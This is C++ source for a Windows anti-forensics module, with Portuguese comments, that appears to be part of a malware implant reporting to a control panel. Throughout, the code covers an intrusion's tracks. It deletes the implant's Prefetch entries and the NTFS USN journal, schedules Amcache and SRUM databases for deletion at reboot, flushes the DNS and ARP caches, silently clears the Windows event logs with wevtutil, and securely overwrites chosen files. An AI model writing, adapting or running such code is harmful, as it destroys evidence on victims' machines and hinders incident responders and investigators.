// language: C++, file: anti_forensics.cpp, target: Windows 10/11 x64
// Limpeza de rastro com escopo: Prefetch so do nosso binario, USN journal por
// FSCTL, Amcache/SRUM agendados para o reboot e rede (DNS/ARP) zerada.

#include "anti_forensics.h"

#include "agent_naming.h"
#include "file_utils.h"

#include <windows.h>
#include <winioctl.h>

#include <cstdio>
#include <cwctype>
#include <string>
#include <vector>

#include "stack_spoof_api.h"

namespace {

bool apagar_arquivo(const std::wstring& caminho) {
    SetFileAttributesW(caminho.c_str(), FILE_ATTRIBUTE_NORMAL);
    return DeleteFileW(caminho.c_str()) != FALSE ||
           GetLastError() == ERROR_FILE_NOT_FOUND;
}

// Sobrescreve com bytes pseudo-aleatorios antes de apagar: o conteudo nao
// sobrevive a recuperacao trivial de cluster livre.
bool apagar_seguro(const std::wstring& caminho) {
    HANDLE arquivo = CreateFileW(caminho.c_str(), GENERIC_WRITE, 0, nullptr,
                                 OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (arquivo != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER tamanho = {};
        if (GetFileSizeEx(arquivo, &tamanho) && tamanho.QuadPart > 0) {
            std::vector<unsigned char> lixo(64 * 1024);
            unsigned seed = 0x9E3779B9u;
            for (unsigned char& byte : lixo) {
                seed = seed * 1664525u + 1013904223u;
                byte = static_cast<unsigned char>(seed >> 24);
            }
            LARGE_INTEGER zero = {};
            SetFilePointerEx(arquivo, zero, nullptr, FILE_BEGIN);
            LONGLONG restante = tamanho.QuadPart;
            while (restante > 0) {
                const DWORD parte = static_cast<DWORD>(
                    restante > static_cast<LONGLONG>(lixo.size()) ? lixo.size() : restante);
                DWORD escrito = 0;
                if (!WriteFile(arquivo, lixo.data(), parte, &escrito, nullptr)) break;
                restante -= escrito;
            }
            FlushFileBuffers(arquivo);
        }
        CloseHandle(arquivo);
    }
    SetFileAttributesW(caminho.c_str(), FILE_ATTRIBUTE_NORMAL);
    return DeleteFileW(caminho.c_str()) != FALSE;
}

bool apagar_arvore(const std::wstring& caminho) {
    const DWORD atributos = GetFileAttributesW(caminho.c_str());
    if (atributos == INVALID_FILE_ATTRIBUTES) return true;
    if (!(atributos & FILE_ATTRIBUTE_DIRECTORY)) return apagar_seguro(caminho);

    WIN32_FIND_DATAW dados = {};
    HANDLE busca = FindFirstFileW((caminho + L"\\*").c_str(), &dados);
    if (busca != INVALID_HANDLE_VALUE) {
        do {
            if (wcscmp(dados.cFileName, L".") == 0 || wcscmp(dados.cFileName, L"..") == 0) continue;
            apagar_arvore(caminho + L"\\" + dados.cFileName);
        } while (FindNextFileW(busca, &dados));
        FindClose(busca);
    }
    RemoveDirectoryW(caminho.c_str());
    return true;
}

std::wstring lower(const std::wstring& texto) {
    std::wstring saida = texto;
    for (wchar_t& ch : saida) ch = static_cast<wchar_t>(towlower(ch));
    return saida;
}

// Prefetch so dos nossos nomes: apagar *.pf do sistema inteiro e rastro novo
// (e quebra o boot do usuario).
int limpar_prefetch() {
    const std::wstring host = naming::process_file_name();
    std::wstring base = host;
    const size_t ponto = base.find_last_of(L'.');
    if (ponto != std::wstring::npos) base = base.substr(0, ponto);

    wchar_t windows[MAX_PATH] = {};
    if (!GetWindowsDirectoryW(windows, MAX_PATH)) return 0;
    const std::wstring pasta = std::wstring(windows) + L"\\Prefetch";
    int apagados = 0;
    WIN32_FIND_DATAW dados = {};
    HANDLE busca = FindFirstFileW((pasta + L"\\*.pf").c_str(), &dados);
    if (busca == INVALID_HANDLE_VALUE) return 0;
    do {
        std::wstring nome = dados.cFileName;
        for (wchar_t& ch : nome) ch = static_cast<wchar_t>(towlower(ch));
        // Prefixo exato: 49 arquivos .pf sumiram com "contem em qualquer
        // lugar". Prefetch de outro app nao e nosso rastro.
        const std::wstring prefixo = lower(base);
        const bool nosso = (prefixo.size() > 3 && nome.rfind(prefixo, 0) == 0) ||
                           nome.rfind(L"finalizad0", 0) == 0 ||
                           nome.rfind(L"stage1", 0) == 0 ||
                           nome.rfind(L"alvo", 0) == 0;
        if (nosso && apagar_arquivo(pasta + L"\\" + dados.cFileName)) ++apagados;
    } while (FindNextFileW(busca, &dados));
    FindClose(busca);
    return apagados;
}

// USN journal: o indice de mudancas do NTFS guarda o nome dos arquivos que
// existiram. FSCTL_DELETE_USN_JOURNAL e o caminho suportado para zerar.
bool limpar_usn(const wchar_t* volume) {
    const std::wstring caminho = std::wstring(L"\\\\.\\") + volume;
    HANDLE disco = CreateFileW(caminho.c_str(), GENERIC_READ | GENERIC_WRITE,
                               FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                               OPEN_EXISTING, 0, nullptr);
    if (disco == INVALID_HANDLE_VALUE) return false;
    DELETE_USN_JOURNAL_DATA dados = {};
    dados.UsnJournalID = 0;
    dados.DeleteFlags = USN_DELETE_FLAG_DELETE;
    DWORD retorno = 0;
    const BOOL ok = DeviceIoControl(disco, FSCTL_DELETE_USN_JOURNAL, &dados,
                                    sizeof(dados), nullptr, 0, &retorno, nullptr);
    const DWORD erro = GetLastError();
    CloseHandle(disco);
    // Journal inexistente (ja zerado por build anterior) tambem e "limpo".
    const bool inativo = erro == ERROR_JOURNAL_NOT_ACTIVE || erro == ERROR_INVALID_FUNCTION;
    if (ok != FALSE || inativo) return true;

    // FSCTL negado (politica/volume): fallback pelo fsutil, que trata o
    // journal do volume com as mesmas permissoes.
    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::wstring linha = L"cmd.exe /c fsutil usn deletejournal /d C: >nul 2>&1";
    if (!CreateProcessW(nullptr, linha.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        return false;
    }
    WaitForSingleObject(pi.hProcess, 20000);
    DWORD codigo = 1;
    GetExitCodeProcess(pi.hProcess, &codigo);
    CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);
    return codigo == 0;
}

void rodar_oculto(const std::wstring& linha) {
    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::wstring comando = linha;
    if (!CreateProcessW(nullptr, comando.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        return;
    }
    WaitForSingleObject(pi.hProcess, 15000);
    CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);
}


}  // namespace

std::string anti_forensics_run(bool logs, const std::vector<std::wstring>& extras) {
    int passos = 0;
    std::string detalhe = "\"prefetch\":";

    const int prefetch = limpar_prefetch();
    passos += prefetch > 0 ? 1 : 0;
    detalhe += std::to_string(prefetch);

    detalhe += ",\"usn\":";
    const bool usn = limpar_usn(L"C:");
    if (usn) ++passos;
    detalhe += usn ? "true" : "false";

    // Amcache e SRUM ficam abertos por servicos: agendar remocao no reboot.
    wchar_t windows[MAX_PATH] = {};
    GetWindowsDirectoryW(windows, MAX_PATH);
    bool agendado = false;
    const std::wstring amcache = std::wstring(windows) +
                                 L"\\AppCompat\\Programs\\Amcache.hve";
    if (GetFileAttributesW(amcache.c_str()) != INVALID_FILE_ATTRIBUTES &&
        MoveFileExW(amcache.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT)) {
        agendado = true;
    }
    const std::wstring srum = std::wstring(windows) +
                              L"\\System32\\sru\\SRUDB.dat";
    if (GetFileAttributesW(srum.c_str()) != INVALID_FILE_ATTRIBUTES &&
        MoveFileExW(srum.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT)) {
        agendado = true;
    }
    if (agendado) ++passos;
    detalhe += ",\"reboot\":";
    detalhe += agendado ? "true" : "false";

    // Rede: cache DNS e ARP nao podem apontar para o painel.
    rodar_oculto(L"cmd.exe /c ipconfig /flushdns >nul 2>&1");
    rodar_oculto(L"cmd.exe /c netsh interface ip delete arpcache >nul 2>&1");
    rodar_oculto(L"cmd.exe /c netsh interface ipv6 delete neighbors >nul 2>&1");
    ++passos;

    // Logs de evento: opt-in (limpar tudo e o IOC classico de T1070.001).
    if (logs) {
        rodar_oculto(L"cmd.exe /c wevtutil cl Security >nul 2>&1");
        rodar_oculto(L"cmd.exe /c wevtutil cl System >nul 2>&1");
        rodar_oculto(L"cmd.exe /c wevtutil cl Application >nul 2>&1");
        rodar_oculto(L"cmd.exe /c wevtutil cl \"Microsoft-Windows-PowerShell/Operational\" >nul 2>&1");
        ++passos;
    }

    int extras_apagados = 0;
    for (const std::wstring& caminho : extras) {
        if (caminho.size() > 3 && apagar_arvore(caminho)) ++extras_apagados;
    }
    if (extras_apagados > 0) ++passos;
    detalhe += ",\"extras\":" + std::to_string(extras_apagados);

    return std::string("{\"ok\":true,\"steps\":") + std::to_string(passos) +
           ",\"detalhe\":{" + detalhe + "}}";
}
